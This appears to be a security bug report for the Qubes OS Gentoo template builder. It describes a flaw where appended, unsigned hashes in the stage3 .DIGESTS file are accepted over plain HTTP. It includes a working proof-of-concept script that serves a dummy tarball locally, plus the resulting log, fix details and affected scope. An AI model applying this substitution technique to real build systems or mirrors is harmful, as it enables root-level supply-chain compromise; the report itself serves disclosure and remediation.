### Qubes OS release

R4.3, qubes-builder-gentoo at c668a71 (main)

### Brief summary

Anyone controlling a Gentoo mirror or the template build's network path can serve their own stage3 tarball and hash file. The build extracts it as root and builds the template from it. The attacker needs no signing key. I reproduced this on Linux: the build script alone reported a good signature on Gentoo's stage3 list, accepted an unsigned hash appended to it and extracted a dummy tarball.

The build checks the `.DIGESTS` signature but reads hashes from the whole file. It accepts an appended hash if the signed part lacks a SHA512 hash. The default download URL is plain http://distfiles.gentoo.org.

### Steps to reproduce

1. On Linux with git, wget, xz, GnuPG and Python 3, save this as `repro.sh` in an empty directory. A local web server supplies the dummy stage3 and its `.DIGESTS`.
```sh
git clone -q https://github.com/QubesOS/qubes-builder-gentoo && git -C qubes-builder-gentoo checkout -q c668a71
d=www/releases/amd64/autobuilds; mkdir -p $d
wget -q -P $d https://distfiles.gentoo.org/releases/amd64/autobuilds/latest-stage3-amd64-systemd.txt
s=$(sed -n 6p $d/latest-stage3-amd64-systemd.txt | cut -d' ' -f1)
mkdir -p $d/$(dirname $s) x chroot && touch x/MODIFIED && tar cJf $d/$s -C x .
{ cat $d/latest-stage3-amd64-systemd.txt; echo '# SHA512 HASH'; (cd $d/$(dirname $s) && sha512sum $(basename $s)); } > $d/$s.DIGESTS
python3 -m http.server -d www 8000 >/dev/null 2>&1 & sleep 1
GNUPGHOME=$(mktemp -d) GENTOO_DISTFILES=http://127.0.0.1:8000 CACHE_DIR=$PWD/cache \
  TEMPLATE_CONTENT_DIR=$PWD/qubes-builder-gentoo/scripts bash qubes-builder-gentoo/prepare-chroot-base $PWD/chroot gentoo; echo "exit code: $?"
ls chroot/MODIFIED; kill $!
```
2. Run `bash repro.sh`.

### Expected behavior

The build stops before extraction because `.DIGESTS` has no signed hash for the tarball.

### Actual behavior

The build script accepts the unsigned hash and extracts the dummy tarball:
```text
gpg: Good signature from "Gentoo Linux Release Engineering (Automated Weekly Release Key) <releng@gentoo.org>" [expired]
stage3-amd64-systemd-20261213T170451Z.tar.xz: OK
  --> Extracting Gentoo gentoo stage3...
chroot/MODIFIED
```
After extraction, the missing `etc` makes `touch` fail and the script exit 1.

### Additional information

- Cause: https://github.com/QubesOS/qubes-builder-gentoo/blob/c668a7141f33dcf48314ce69541f9b95260cad68/prepare-chroot-base#L51-L58
- Fix: QubesOS/qubes-builder-gentoo#15 downloads over HTTPS and reads hashes only from verified signed output, ignoring appended lines. At 5c2610a, the same script stops with `--> Wrong checksum for stage3-amd64-systemd-20261213T170451Z.tar.xz` and extracts nothing.
- Only users building their own Gentoo template are affected. Neither R4.3 template repository lists a Gentoo template ([templates-community](https://yum.qubes-os.org/r4.3/templates-community/rpm/), [templates-community-testing](https://yum.qubes-os.org/r4.3/templates-community-testing/rpm/)).
- Proof (script and both logs, run on 16 Dec 2026 on Ubuntu 24.04 with GnuPG 2.4.4): https://github.com/faycalbaklouti/qubes-os-security-lab/blob/2c82605bf2b9a55c29ad146c0cfe5b9cd8a3c4d0/proofs/QubesOS__qubes-issues__11386-steps-20261216/README.md

Written with AI assistance: an AI agent ran the steps and wrote this text, and no person checked them by hand.
